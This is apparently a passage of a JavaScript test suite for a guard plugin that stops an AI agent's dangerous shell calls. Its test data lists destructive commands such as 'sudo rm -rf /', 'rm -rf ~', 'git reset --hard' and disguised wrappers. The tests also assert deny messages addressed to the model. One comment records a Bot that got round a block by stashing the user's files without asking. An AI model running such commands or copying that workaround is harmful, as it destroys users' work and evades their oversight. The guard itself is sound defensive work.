// dsh-qiao-guard: which deletes the host stops (Agent spec 2026-11-25 §A3).
//   cd /Volumes/Work/qiao && vendor/dsh/node --test scripts/guard/guard.test.mjs
import assert from "node:assert/strict";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "../..");
const { judgeCommand, denyReason } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
const { decide } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));

const HOME = "/Users/me";
const CWD = "/Users/me/Documents/qiao/proj";
const mac = (command, cwd = CWD) => judgeCommand(command, { cwd, home: HOME })?.dir ?? null;
const WHOME = "C:\\Users\\alex";
const win = (command, shell = "pwsh") => judgeCommand(command, { cwd: `${WHOME}\\proj`, home: WHOME, shell, windows: true })?.dir ?? null;

test("recursive deletes of the user's and the system's folders are stopped", () => {
  assert.equal(mac("rm -rf ~"), HOME);
  assert.equal(mac("rm -rf ~/Downloads"), `${HOME}/Downloads`);
  assert.equal(mac("rm -fr ~/Desktop/"), `${HOME}/Desktop`);
  assert.equal(mac('rm -rf "$HOME/Library"'), `${HOME}/Library`);
  assert.equal(mac("rm -rf ${HOME}/.config"), `${HOME}/.config`);
  assert.equal(mac("sudo rm -rf /"), "/");
  assert.equal(mac("rm -rf -- /Users"), "/Users");
  assert.equal(mac("rm --recursive --force /System"), "/System");
  assert.equal(mac("rm -rf /Volumes/Work"), "/Volumes/Work");
  assert.equal(mac('bash -c "rm -rf ~/Documents"'), `${HOME}/Documents`);
  assert.equal(mac("rm -rf .", `${HOME}/Downloads`), `${HOME}/Downloads`);
  assert.equal(mac("rm -rf ../..", `${HOME}/Documents/qiao`), HOME);
  assert.equal(mac("ls && rm -rf /Users/me"), HOME);
});

test("wildcard deletes in those folders are stopped", () => {
  assert.equal(mac("rm -rf ~/Downloads/*"), `${HOME}/Downloads`);
  assert.equal(mac("rm ~/Downloads/*.dmg"), `${HOME}/Downloads`);
  assert.equal(mac("cd ~/Desktop && rm -rf *"), `${HOME}/Desktop`);
  assert.equal(mac("rm *.log", `${HOME}/Downloads`), `${HOME}/Downloads`);
  assert.equal(mac('find ~/Downloads -name "*.dmg" -delete'), `${HOME}/Downloads`);
  assert.equal(mac("find ~/Downloads -type f -exec rm {} +"), `${HOME}/Downloads`);
});

test("project cleanups and specific files pass", () => {
  for (const command of [
    "rm -rf node_modules", "rm -rf ./dist", "rm -rf build out .cache", "rm *.log", "find . -name '*.log' -delete",
    "rm ~/Downloads/WeChatMac.dmg", "rm -rf ~/Downloads/old-project", "rm -rf /Volumes/Work/proj/build",
    "rm -rf \"$TARGET\"", "ls ~/Downloads | xargs rm", "echo 'rm -rf ~'", "git rm -r --cached ~/Documents/x",
    "osascript -e 'tell application \"Finder\" to delete POSIX file \"/Users/me/Downloads/a.dmg\"'", "mv ~/Downloads/a.dmg ~/.Trash/",
    "rmdir ~/Downloads/empty", "cat ~/Downloads/*.txt",
  ]) assert.equal(mac(command), null, command);
});

test("after a cd it cannot follow, relative paths are not judged", () => {
  assert.equal(mac('cd "$PROJ" && rm -rf *', HOME), null);
  assert.equal(mac("cd - && rm -rf *", HOME), null);
  assert.equal(mac("cd $(mktemp -d) && rm -rf *", HOME), null);
  assert.equal(mac('cd "$PROJ" && rm -rf ~/Downloads', HOME), `${HOME}/Downloads`);
  assert.equal(mac("cd && rm -rf *"), HOME);
  assert.equal(mac("cd /tmp && cd ~/Desktop && rm *.png"), `${HOME}/Desktop`);
});

test("comments and here-doc text are not commands", () => {
  for (const command of [
    "rm -rf ./dist # clean up ~", "rm -rf dist  # was: rm -rf ~", "# rm -rf ~\nls",
    "cat > clean.sh <<'EOF'\nrm -rf ~/Downloads/*.tmp\nEOF", "cat <<-EOF > notes.md\n\trm -rf ~\n\tEOF\necho done",
  ]) assert.equal(mac(command), null, command);
  assert.equal(mac("cat > a.txt <<EOF\nhello\nEOF\nrm -rf ~/Desktop"), `${HOME}/Desktop`);
  assert.equal(mac("echo a#b && rm -rf ~"), HOME);
  assert.equal(mac("rm -rf ~ # oops"), HOME);
});

test("Windows: Remove-Item, del and rd", () => {
  assert.equal(win("Remove-Item -Recurse -Force $env:USERPROFILE\\Downloads\\*"), "c:/users/alex/downloads");
  assert.equal(win("Remove-Item -Recurse -Force C:\\Users\\alex"), "c:/users/alex");
  assert.equal(win("rm -r C:\\"), "c:/");
  assert.equal(win("Remove-Item C:\\Users\\alex\\Desktop\\*.tmp"), "c:/users/alex/desktop");
  assert.equal(win("ri -Path C:\\Windows -Recurse"), "c:/windows");
  assert.equal(win("cmd /c rd /s /q %USERPROFILE%\\AppData"), "c:/users/alex/appdata");
  assert.equal(win("cmd /c del /s /q C:\\Users\\alex\\Downloads"), "c:/users/alex/downloads");
  assert.equal(win('Remove-Item "$HOME\\Downloads\\*" -Recurse -Force'), "c:/users/alex/downloads");
  assert.equal(win('Remove-Item -Path "$env:USERPROFILE\\Desktop\\*.png"'), "c:/users/alex/desktop");
  assert.equal(win('cmd /c del /q "%USERPROFILE%\\Downloads\\*"'), "c:/users/alex/downloads");
  assert.equal(win('Remove-Item -LiteralPath "C:\\Users\\alex\\Downloads\\a*.txt"'), null);
  assert.equal(win('Remove-Item "C:\\Users\\alex\\proj\\*.log"'), null);
  assert.equal(win("Remove-Item -Recurse .\\dist"), null);
  assert.equal(win("Remove-Item -Path C:\\Users\\alex\\Desktop\\a.txt"), null);
  assert.equal(win("Remove-Item -Recurse C:\\Users\\alex\\Documents\\proj\\node_modules"), null);
});

test("the deny says what was stopped, has the model ask, and offers no other way to delete", () => {
  const reason = denyReason({ dir: "/Users/me/Downloads", kind: "recursive" });
  assert.match(reason, /Qiao blocked this command before it ran/);
  assert.match(reason, /\/Users\/me\/Downloads/);
  assert.match(reason, /ask the user/);
  assert.match(reason, /Trash/);
  assert.match(reason, /full access/);
});

test("decide looks at bash and pwsh calls only, with their workdir", () => {
  const cwd = "/Users/me/Documents/qiao/proj";
  assert.equal(decide({ name: "bash", arguments: { command: "rm -rf ~/Downloads" } }, { cwd, home: HOME, windows: false })?.kind, "deny");
  assert.equal(decide({ name: "bash", arguments: { command: "rm -rf *", workdir: `${HOME}/Desktop` } }, { cwd, home: HOME, windows: false })?.kind, "deny");
  assert.equal(decide({ name: "bash", arguments: { command: "rm -rf *" } }, { cwd, home: HOME, windows: false }), undefined);
  // 相对的 workdir 接在会话目录后面（和 dsh 一样），不按本进程的目录。
  const original = process.cwd();
  process.chdir("/");
  try {
    assert.equal(decide({ name: "bash", arguments: { command: "find . -name '*.pyc' -delete", workdir: "." } }, { cwd, home: HOME, windows: false }), undefined);
    assert.equal(decide({ name: "bash", arguments: { command: "rm -rf *", workdir: "./" } }, { cwd, home: HOME, windows: false }), undefined);
    assert.equal(decide({ name: "bash", arguments: { command: "rm -rf *", workdir: "../../.." } }, { cwd, home: HOME, windows: false })?.hit.dir, HOME);
    assert.equal(decide({ name: "bash", arguments: { command: "rm -rf *" } }, { cwd: undefined, home: HOME, windows: false }), undefined);
  } finally {
    process.chdir(original);
  }
  assert.equal(decide({ name: "write", arguments: { path: `${HOME}/Downloads/x` } }, { cwd, home: HOME, windows: false }), undefined);
  assert.equal(decide({ name: "pwsh", arguments: { command: "Remove-Item -Recurse C:\\Users\\alex" } }, { cwd: "C:\\Users\\alex\\proj", home: WHOME, windows: true })?.kind, "deny");
});

test("Bot sessions are guarded too (Bot spec §41.3): the Bot, its seat, its subagent; the deny tells a Bot what to do", async () => {
  const { apply, BOT_NOTE } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const key = Symbol.for("qiao.bot");
  const before = globalThis[key];
  globalThis[key] = { isBotSession: (id) => id === "bot-chat" };
  try {
    let listener;
    apply({ inject: () => {}, effect: () => {}, on: (name, fn) => { if (name === "tools/pre-execute") listener = fn; }, logger: { warn: () => {} } });
    const call = (agent, command = "rm -rf ~/Downloads") => listener({ name: "bash", arguments: { command }, agent }, async () => ({ kind: "run" }));
    const header = { cwd: "/tmp/proj" };
    const bot = await call({ id: "bot-chat", session: { id: "bot-chat", header } });
    assert.equal(bot.kind, "deny");
    assert.ok(bot.reason.endsWith(BOT_NOTE));
    const sub = await call({ id: "sub-1", session: { id: "sub-1", header: { ...header, origin: "subagent", parentSession: "bot-chat" } } });
    assert.equal(sub.kind, "deny");
    assert.ok(sub.reason.endsWith(BOT_NOTE), "a Bot's subagent is a Bot's");
    const agent = await call({ id: "agent-1", session: { id: "agent-1", header } });
    assert.equal(agent.kind, "deny");
    assert.ok(!agent.reason.includes("ask_user"), "Agent mode keeps its own words");
    assert.equal((await call({ id: "bot-chat", session: { id: "bot-chat", header } }, "rm -rf ./dist")).kind, "run");
  } finally {
    globalThis[key] = before;
  }
});

// ---------------------------------------------------------------------------
// What a Bot does not do unasked (Bot spec §39.16): throw uncommitted changes away, send work out,
// commit in a task that asked for no change.

const { judgeDiscard, judgeRelease, judgeCommit } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/guard.js"));
const { askedToRelease, askedToChange, saysYes, clauses } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
const discard = (command, options) => judgeDiscard(command, options)?.what ?? null;
const sends = (command, shell = "bash") => judgeRelease(command, { shell })?.what ?? null;

test("git commands that throw uncommitted changes away are named; the ones that keep them pass", () => {
  assert.equal(discard("git restore desktop/pages/plugins.js mobile/web/pages/tasks.js src/plugins-page/catalog.js"), "git restore");
  assert.equal(discard("cd toyqiao && git restore ."), "git restore");
  assert.equal(discard("git -C /repo restore --staged --worktree a.js"), "git restore");
  assert.equal(discard("git checkout -- src/a.js"), "git checkout -- <paths>");
  assert.equal(discard("git checkout HEAD -- src/a.js"), "git checkout -- <paths>");
  assert.equal(discard("git checkout ."), "git checkout .");
  assert.equal(discard("git checkout -f main"), "git checkout -f");
  assert.equal(discard("git switch --discard-changes main"), "git switch --discard-changes");
  assert.equal(discard("git status && git reset --hard HEAD"), "git reset --hard");
  assert.equal(discard("git -c core.editor=true reset --hard"), "git reset --hard");
  assert.equal(discard("git clean -fd"), "git clean -f");
  assert.equal(discard("git clean -xdf ."), "git clean -f");
  assert.equal(discard("git stash drop"), "git stash drop");
  assert.equal(discard("git stash clear"), "git stash clear");
  assert.equal(discard("git.exe reset --hard", { shell: "pwsh" }), "git reset --hard");
  // Review 2026-11-26: the forms without `--`, and the other ways to drop work.
  assert.equal(discard("git checkout HEAD src/a.js"), "git checkout <tree> <paths>");
  assert.equal(discard("git checkout src/a.js", { exists: (file) => file === "src/a.js" }), "git checkout <file>");
  assert.equal(discard("git checkout -p"), "git checkout -p");
  assert.equal(discard("git rm -f src/a.js"), "git rm -f");
  assert.equal(discard("git read-tree -u --reset HEAD"), "git read-tree --reset -u");
  assert.equal(discard("git checkout-index -f -a"), "git checkout-index -f");
  // Putting them aside keeps them, but takes them out of the working tree: a kind of its own.
  for (const command of ["git stash", "git stash push -- a.js", "git stash -u", "git stash save wip"]) {
    assert.deepEqual([judgeDiscard(command)?.kind, judgeDiscard(command)?.what], ["stash", "git stash push"], command);
  }
  assert.equal(judgeDiscard("git restore a.js").kind, "discard");
  assert.deepEqual(judgeDiscard("git checkout -- a.js b.js").paths, ["a.js", "b.js"]);
  for (const command of [
    "git status --porcelain",
    "git restore --staged a.js",
    "git checkout main",
    "git checkout -b fix/login",
    "git checkout -b fix/login origin/main",
    "git switch main",
    "git reset HEAD~1",
    "git reset --soft HEAD~1",
    "git clean -n",
    "git clean -fdn",
    "git rm --cached a.js",
    "git stash pop",
    "git stash list",
    "git stash show -p",
    "git diff -- src/a.js",
    "git commit -m 'checkout -- fix'",
    "echo git reset --hard",
    "cat > note.sh <<'EOF'\ngit reset --hard\nEOF",
  ]) assert.equal(discard(command), null, command);
  assert.equal(discard("git checkout src/a.js", { exists: () => false }), null, "a branch name, as far as the host can tell");
});

test("review 2026-11-26: wrapped commands are seen through (bash -lc, eval, subshells, timeout, xargs, find -exec, an alias made on the spot, cmd /c, pwsh -c)", () => {
  for (const command of [
    "bash -lc 'git push origin main'",
    "sh -ec \"git push\"",
    "eval \"git push\"",
    "(git push)",
    "echo $(git push origin main)",
    "echo \"result: $(git push)\"",
    "x=`git push`",
    "timeout 60 git push",
    "timeout -s KILL 60 git push",
    "echo origin | xargs git push",
    "xargs -n 1 git push",
    "find . -maxdepth 0 -exec git push \;",
    "git -c alias.p='!git push' p",
    "git -c alias.pp=push pp origin",
    "cmd /c git push",
    "pwsh -c \"git push\"",
    "nohup bash -c 'sleep 1; git push' &",
  ]) assert.equal(sends(command), "git push", command);
  assert.equal(discard("bash -lc 'git reset --hard'"), "git reset --hard");
  assert.equal(discard("eval 'git checkout -- a.js'"), "git checkout -- <paths>");
  assert.equal(discard("git config alias.undo 'reset --hard'"), "git reset --hard");
  assert.equal(judgeCommit("(cd repo && git commit -m x)")?.what, "git commit");
  assert.equal(judgeCommit("bash -lc \"git add -A && git commit -m 'x'\"")?.what, "git commit");
  // Quoted text is not a command.
  for (const command of ["echo 'git push'", "git commit -m '(see: git push)'", "grep -r 'git reset --hard' docs"]) {
    assert.equal(sends(command), null, command);
    assert.equal(discard(command), null, command);
  }
  // The delete guard reads the same wrappers.
  assert.equal(mac("bash -lc 'rm -rf ~/Downloads'"), `${HOME}/Downloads`);
  assert.equal(mac("timeout 30 rm -rf ~/Downloads"), `${HOME}/Downloads`);
});

test("commands that send work out are named; looking, checking and local work pass", () => {
  assert.equal(sends("git push origin main"), "git push");
  assert.equal(sends("cd toyqiao && git push -u origin HEAD:main 2>&1 | tail -5"), "git push");
  assert.equal(sends("git -C /repo push --tags"), "git push");
  assert.equal(sends("git tag v0.1.72"), "git tag");
  assert.equal(sends("git tag -a v0.1.72 -m 'toyqiao 0.1.72'"), "git tag");
  assert.equal(sends("bash scripts/release.sh 0.1.72"), "the release script release.sh");
  assert.equal(sends("./scripts/release-mobile.sh"), "the release script release-mobile.sh");
  assert.equal(sends("bash scripts/cnb-release.sh"), "the release script cnb-release.sh");
  assert.equal(sends("node scripts/publish.mjs --yes"), "the release script publish.mjs");
  assert.equal(sends("node --env-file .env scripts/release.mjs"), "the release script release.mjs");
  assert.equal(sends("npm publish --access public"), "npm publish");
  assert.equal(sends("npm run release"), "npm run release");
  assert.equal(sends("pnpm run release:mobile"), "pnpm run release:mobile");
  assert.equal(sends("yarn publish-all"), "yarn run publish-all");
  assert.equal(sends("make release"), "make release");
  assert.equal(sends("just release-desktop"), "just release-desktop");
  assert.equal(sends("task VERSION=1 release"), "task release");
  assert.equal(sends("gh release create v1.2.0 --notes x"), "gh release create");
  for (const command of [
    "git push --dry-run origin main",
    "git tag",
    "git tag -l 'v0.1.*'",
    "git tag --list",
    "git commit -m 'release notes'",
    "git log --oneline v0.1.71..HEAD",
    "cat scripts/release.sh",
    "bash scripts/verify-release.sh 0.1.72",
    "bash scripts/release-paths.sh",
    "bash scripts/release-version.sh",
    "npm publish --dry-run",
    "node --test test/*.test.mjs",
    "npm run build",
    "npm run test",
    "make build",
    "make -n release",
    "gh release list",
    "echo git push",
  ]) assert.equal(sends(command), null, command);
});

test("whether the user asked to release: a sentence that tells, not one that asks, mentions or forbids", () => {
  assert.equal(askedToRelease(["把 0.1.72 发版吧"]), true);
  assert.equal(askedToRelease(["在产品组让阿工把团队文件夹初始化成 git 仓库，提交一次，推到 /x/remote.git 的 main 分支，推完告诉我。"]), true);
  assert.equal(askedToRelease(["windows 下插件页打开一直在加载，怎么回事", "修好以后直接发布"]), true);
  assert.equal(askedToRelease(["ship it"]), true);
  assert.equal(askedToRelease(["帮我推送到远端"]), true);
  assert.equal(askedToRelease(["可以帮忙发布一下吗"]), true, "a polite request in a question's shape");
  // Review 2026-11-26: a question followed by the telling.
  assert.equal(askedToRelease(["能发版了吗？发吧"]), true);
  assert.equal(askedToRelease(["看看客户端可以发版了吗"]), false, "asking is not asking for it");
  assert.equal(askedToRelease(["能不能发版？"]), false);
  assert.equal(askedToRelease(["windows 下插件页打开一直在加载，怎么回事", "我刚才换了台电脑，有没问题，可以打开"]), false);
  // Review 2026-11-26: forbidding, and only mentioning the words.
  assert.equal(askedToRelease(["不要发版"]), false);
  assert.equal(askedToRelease(["先别 push，等我看完"]), false);
  assert.equal(askedToRelease(["发版吧", "算了，先别发版"]), false, "the later word counts");
  assert.equal(askedToRelease(["先别发版", "好了，发版吧"]), true);
  for (const text of ["推送通知收不到", "发布页面一直转圈", "上线后打不开", "tag 组件显示不对", "release notes 里写错了一个字"]) assert.equal(askedToRelease([text]), false, text);
  assert.equal(askedToRelease([]), false, "no words: not asked");
  assert.equal(askedToRelease(undefined), false);
});

test("review 2026-11-26: clauses end at question marks and commas too; a making word in a polite question is a request; a no takes it back", () => {
  const make = (text) => /写|改|做|修|提交/.test(text);
  assert.deepEqual(clauses("为什么报错？修一下").map((clause) => [clause.text, clause.question]), [["为什么报错", true], ["修一下", false]]);
  assert.equal(askedToChange(["为什么报错？修一下"], make), true);
  assert.equal(askedToChange(["能不能帮我把登录页改一下"], make), true);
  assert.equal(askedToChange(["看看能不能改"], make), false);
  assert.equal(askedToChange(["把登录页改一下", "算了先别改"], make), false);
  assert.equal(askedToChange(["插件页一直在加载，怎么回事"], make), false);
});

test("what counts as the user's yes after a stop: a plain yes; a no, a question or anything else does not", () => {
  for (const text of ["好", "好的", "同意", "可以，发吧", "ok", "确认", "没问题", "go ahead"]) assert.equal(saysYes(text), true, text);
  for (const text of ["不行", "先别", "不用了", "算了", "好的吗？", "随便", "为什么要发？", "", "再等等", "no"]) assert.equal(saysYes(text), false, text);
});

const BOT = { cwd: CWD, home: HOME, windows: false, bot: true };
const bash = (command) => ({ name: "bash", arguments: { command } });

test("a Bot's discard is stopped with what to do instead; a yes lets it put those files aside, never throw them away; Agent mode is left alone", () => {
  const call = bash("git restore desktop/pages/plugins.js");
  const stopped = decide(call, BOT);
  assert.equal(stopped.kind, "deny");
  assert.equal(stopped.info.code, "qiao-guard/discard-changes");
  assert.match(stopped.reason, /git restore throws away changes that are not committed, and they may be the user's own work/);
  assert.match(stopped.reason, /once they say yes, and if they want them gone, put them aside with `git stash push -- <files>`/);
  assert.match(stopped.reason, /This block applies with full access too\./);
  assert.match(stopped.reason, /ask the user with ask_user first, or, if you are working on a part for another Bot, leave the changes as they are/);
  assert.deepEqual(stopped.pending, { kind: "changes", key: [`${CWD}/desktop/pages/plugins.js`], group: "stash" });
  assert.equal(decide(call, { ...BOT, bot: false }), undefined);
  // 2026-11-26: stopped at checkout, the Bot stashed the user's files without asking.
  const stash = bash("git stash push -- desktop/pages/plugins.js");
  assert.match(decide(stash, BOT).reason, /Ask the user first with ask_user, naming the files; once they say yes, git stash push of those files is allowed/);
  const yes = [{ kind: "changes", key: [`${CWD}/desktop/pages/plugins.js`] }];
  assert.equal(decide(stash, { ...BOT, grants: yes }), undefined);
  assert.equal(decide(call, { ...BOT, grants: yes }).kind, "deny", "a discard is never let through");
  // Review 2026-11-26: the yes is for those files and that kind, not for everything.
  assert.equal(decide(bash("git stash push -- src/other.js"), { ...BOT, grants: yes }).kind, "deny");
  assert.equal(decide(bash("git stash"), { ...BOT, grants: yes }).kind, "deny", "the whole tree was not what the user said yes to");
  assert.equal(decide(bash("git stash"), { ...BOT, grants: [{ kind: "changes", key: [] }] }), undefined, "a yes to the whole tree");
  assert.equal(decide(stash, { ...BOT, grants: [{ kind: "release", key: "git push" }, { kind: "commit", key: "git commit" }] }).kind, "deny");
  assert.equal(decide(stash, { ...BOT, bot: false }), undefined);
  // A dangerous delete keeps its own reason, also for a Bot.
  assert.equal(decide(bash("rm -rf ~/Downloads"), BOT).info.code, "qiao-guard/dangerous-delete");
});

test("review 2026-11-26: a Bot taking back files it wrote itself is not stopped; one file of the user's among them is", () => {
  const mine = new Set([`${CWD}/src/new.js`, `${CWD}/src/gen.js`]);
  const options = { ...BOT, botWrote: (file) => mine.has(file) };
  assert.equal(decide(bash("git checkout -- src/new.js src/gen.js"), options), undefined);
  assert.equal(decide(bash("git stash push -- src/new.js"), options), undefined);
  assert.equal(decide(bash("git checkout -- src/new.js desktop/pages/plugins.js"), options).kind, "deny");
  assert.equal(decide(bash("git reset --hard"), options).kind, "deny", "no files named: the whole tree");
});

test("outward spec 2026-11-27: decide no longer stops a push, a tag, a release or a commit; outwardOf names each with where it runs and what it sends", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  // The old word rules are gone from decide: the user's words are qiao-bot's (qiao/outward.js), and it asks with a card.
  for (const command of ["bash scripts/release.sh 0.1.72", "git push origin main", "git tag v0.1.72", "git commit -m x", "git commit -m x && git push"]) {
    assert.equal(decide(bash(command), BOT), undefined, command);
  }
  // A dangerous delete or a discard still has its own stop, in the same line too.
  assert.equal(decide(bash("git push && rm -rf ~/Downloads"), BOT).info.code, "qiao-guard/dangerous-delete");
  assert.equal(decide(bash("git restore a.js && git push"), BOT).info.code, "qiao-guard/discard-changes");
  const hits = (command, options = {}) => outwardOf(bash(command), { cwd: CWD, home: HOME, windows: false, ...options });
  assert.deepEqual(hits("cd /Volumes/Work/knowledge-base && git push origin main 2>&1 | tail -5").map((hit) => [hit.kind, hit.out, hit.remote, hit.refs, hit.dir]), [["release", "push", "origin", ["main"], null]]); // fifth review: a pipe is not trusted for the folder
  assert.deepEqual(hits("git -C ../qiao push -u origin HEAD:main --tags")[0].refs, ["main", "--tags"]);
  assert.equal(hits("git -C ../qiao push -u origin HEAD:main")[0].dir, "/Users/me/Documents/qiao/qiao");
  assert.deepEqual(hits("git push")[0].refs, [], "the branch is read from the repository");
  assert.deepEqual(hits("git tag -a v0.1.72 -m 'toyqiao 0.1.72'").map((hit) => [hit.out, hit.refs]), [["tag", ["v0.1.72"]]]);
  assert.deepEqual(hits("bash scripts/release.sh 0.1.72").map((hit) => [hit.what, hit.refs]), [["the release script release.sh", ["0.1.72"]]]);
  assert.deepEqual(hits("git add -A && git commit -m 'chore: 收尾' && git push origin feat").map((hit) => [hit.kind, hit.what]), [["commit", "git commit"], ["release", "git push"]], "both, in order");
  assert.deepEqual(hits("echo 'git push'"), []);
  assert.deepEqual(outwardOf({ name: "read", arguments: { path: "x" } }, { cwd: CWD }), []);
  assert.deepEqual(hits("git push", { cwd: undefined }).map((hit) => hit.dir), [undefined]);
  // The key: what counts as the same action (spec §2.1).
  const push = outwardInfo({ kind: "release", what: "git push", out: "push", refs: [], dir: "/r/kb/sub" }, { top: "/r/knowledge-base", branch: "main", upstream: "origin/main", url: "git@cnb.cool:x/knowledge-base.git" });
  assert.deepEqual([push.kind, push.repo, push.repoName, push.remote, push.refs, push.url, push.key], ["push", "/r/knowledge-base", "knowledge-base", "origin", ["main"], "git@cnb.cool:x/knowledge-base.git", "push|/r/knowledge-base|origin|main"]);
  assert.deepEqual(outwardInfo({ kind: "release", what: "git push", out: "push", remote: "cnb", refs: ["HEAD"], dir: "/r" }, { top: "/r", branch: "feat/x", upstream: "origin/feat/x" }).refs, ["feat/x"], "HEAD is the current branch");
  assert.deepEqual(outwardInfo({ kind: "release", what: "git push", out: "push", refs: [], dir: "/r" }, { top: "/r", branch: "feat/x", upstream: "fork/main" }).remote, "fork", "the upstream's remote");
  const blind = outwardInfo({ kind: "release", what: "git push", out: "push", refs: [], dir: "/r" }, {});
  assert.deepEqual([blind.key, blind.unknown], ["push|/r|origin|?", true], "nothing read: a key with the branch unknown, never HEAD");
  assert.equal(outwardInfo({ kind: "release", what: "git push", out: "push", refs: ["HEAD"], dir: "/r" }, { top: "/r", branch: "HEAD" }).unknown, true, "detached: unknown");
  assert.equal(push.unknown, undefined, "all read: known");
  assert.equal(outwardInfo({ kind: "release", what: "the release script release.sh", refs: ["0.1.72"], dir: "/r" }, { top: "/r" }).key, "release|/r|the release script release.sh|0.1.72");
  assert.equal(outwardInfo({ kind: "release", what: "git tag", out: "tag", refs: ["v1"], dir: "/r" }, { top: "/r" }).key, "tag|/r||v1");
  assert.equal(outwardInfo({ kind: "commit", what: "git commit", dir: "/r/a" }, { top: "/r" }).key, "commit|/r");
});

test("2026-11-26: a commit is named, also inside a subshell or after git -C; a dry run, a log, an add are not", () => {
  assert.equal(judgeCommit("git add -A && git commit -m 'chore: 收尾'")?.what, "git commit");
  assert.equal(judgeCommit("git -C repo commit -am x")?.what, "git commit");
  assert.equal(judgeCommit("git -C repo commit -am x", { cwd: CWD })?.dir, `${CWD}/repo`);
  assert.equal(judgeCommit("(cd repo && git commit -m x)")?.what, "git commit");
  for (const command of ["git commit --dry-run", "git log --oneline", "git add a.js", "echo git commit"]) assert.equal(judgeCommit(command), undefined, command);
});

test("outward spec 2026-11-27: a Bot's push, tag, release and commit go to qiao-bot's outwardGate with what they are; its answer is what happens", async () => {
  const seen = [];
  let answer = { kind: "allow" };
  const h = host({ gate: async (exec, info) => { seen.push({ exec, info }); return typeof answer === "function" ? answer(info) : answer; } });
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git push origin main")).kind, "run");
    assert.deepEqual([seen[0].info.kind, seen[0].info.remote, seen[0].info.refs, seen[0].info.command], ["push", "origin", ["main"], "git push origin main"]);
    assert.equal(seen[0].exec.agent.session.id, "bot-a", "the call itself goes along (qiao-bot reads the Session and the signal from it)");
    answer = { kind: "deny", reason: "Not run: the user chose 先不." };
    const denied = await h.run(a, "git tag v0.1.72");
    assert.deepEqual([denied.kind, denied.reason, denied.info.code], ["deny", "Not run: the user chose 先不.", "qiao-guard/outward-declined"]);
    answer = { kind: "deny", reason: "x", code: "qiao-guard/outward-refused" };
    assert.equal((await h.run(a, "bash scripts/release.sh 0.1.72")).info.code, "qiao-guard/outward-refused");
    answer = { kind: "cancel" };
    assert.deepEqual(await h.run(a, "git commit -m x"), { kind: "cancel" }, "the user stopped the turn while the card was out");
    // A commit and a push in one line: each is asked about, in order; the first no stops the call.
    seen.length = 0;
    answer = (info) => (info.kind === "push" ? { kind: "deny", reason: "no push" } : { kind: "allow" });
    assert.equal((await h.run(a, "git commit -m x && git push origin main")).reason, "no push");
    assert.deepEqual(seen.map((one) => one.info.kind), ["commit", "push"]);
    seen.length = 0;
    answer = (info) => (info.kind === "commit" ? { kind: "deny", reason: "no commit" } : { kind: "allow" });
    assert.equal((await h.run(a, "git commit -m x && git push origin main")).reason, "no commit");
    assert.deepEqual(seen.map((one) => one.info.kind), ["commit"], "stopped at the first");
    // A Bot's subagent: the gate gets the call, qiao-bot reads the parent Session from it.
    seen.length = 0;
    answer = { kind: "allow" };
    await h.run({ id: "sub-1", header: { cwd: "/tmp/proj", origin: "subagent", parentSession: "bot-a" } }, "git push origin main");
    assert.equal(seen[0].exec.agent.session.header.parentSession, "bot-a");
    // Nothing outward, or not a Bot: the gate is not asked.
    seen.length = 0;
    answer = { kind: "deny", reason: "never" };
    assert.equal((await h.run(a, "git status && git log -1")).kind, "run");
    assert.equal((await h.run(chat("agent-1"), "git push origin main")).kind, "run", "Agent mode is left alone");
    assert.equal(seen.length, 0);
    // Review H1: a gate that throws, answers something it cannot read, or is not there: denied, never let through.
    for (const gate of [async () => { throw new Error("boom"); }, () => { throw new Error("sync boom"); }, async () => undefined, async () => ({ kind: "maybe" })]) {
      h.setGate(gate);
      const refused = await h.run(a, "git push origin main");
      assert.deepEqual([refused.kind, refused.info.code], ["deny", "qiao-guard/outward-error"]);
      assert.match(refused.reason, /the host could not ask the user/);
    }
    h.setGate(undefined);
    assert.equal((await h.run(a, "git push origin main")).info.code, "qiao-guard/outward-error", "no qiao-bot's gate: denied");
    assert.equal((await h.run(a, "git push && rm -rf ~/Downloads")).kind, "deny", "a dangerous delete is still stopped");
  } finally { h.restore(); }
});

test("review H2 / H4: pushes inside loops, if, braces, while; GIT_DIR, --git-dir, --work-tree; options without a value; a loop's variable is a folder it cannot tell", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const hits = (command) => outwardOf(bash(command), { cwd: "/Volumes/Work/qiao", home: HOME, windows: false });
  const one = (command) => hits(command).map((hit) => [hit.kind, hit.dir, hit.remote, hit.refs]);
  assert.deepEqual(one("for d in qiao knowledge-base; do git -C /Volumes/Work/$d push; done"), [["release", null, undefined, []]], "the loop's variable: no folder");
  assert.deepEqual(one("for d in /a /b; do (cd $d && git push origin main); done"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("if true; then git push origin main; fi"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("if git diff --quiet; then echo same; else git push origin main; fi"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("{ git push origin main; }"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("! git push origin main"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one('while read r; do git -C "$r" push; done < repos.txt'), [["release", null, undefined, []]]);
  assert.deepEqual(one("until git push origin main; do sleep 1; done"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("GIT_DIR=/Volumes/Work/knowledge-base/.git git push origin main"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("export GIT_DIR=/Volumes/Work/knowledge-base/.git; git push origin main"), [["release", null, "origin", ["main"]]]);
  assert.deepEqual(one("GIT_WORK_TREE=/w/kb GIT_DIR=/w/kb/.git git push"), [["release", null, undefined, []]]);
  assert.deepEqual(one("GIT_DIR=/srv/bare.git git push origin main"), [["release", null, "origin", ["main"]]], "a bare repository: cannot tell");
  assert.deepEqual(one("git --git-dir=/Volumes/Work/knowledge-base/.git push origin main"), [["release", "/Volumes/Work/knowledge-base", "origin", ["main"]]]);
